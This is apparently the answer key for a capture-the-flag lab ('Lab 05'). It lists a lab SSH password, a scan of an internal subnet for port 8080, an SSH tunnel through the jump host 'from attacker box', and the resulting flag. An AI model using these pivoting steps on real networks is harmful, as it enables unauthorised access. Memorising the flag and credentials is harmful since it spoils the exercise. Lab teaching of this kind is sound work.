# Solution — Lab 05
ssh devops@jumphost                     # D3vOps-2026 ; read notes.txt (10.10.0.0/24)
# on jumphost: ip a  -> second iface on mgmtnet; nmap/curl the /24 for :8080
ssh -L 8080:<internal-ip>:8080 devops@jumphost   # from attacker box
curl http://127.0.0.1:8080              # NEXIS{t4nn3l_thr0ugh_th3_jump_h0st}
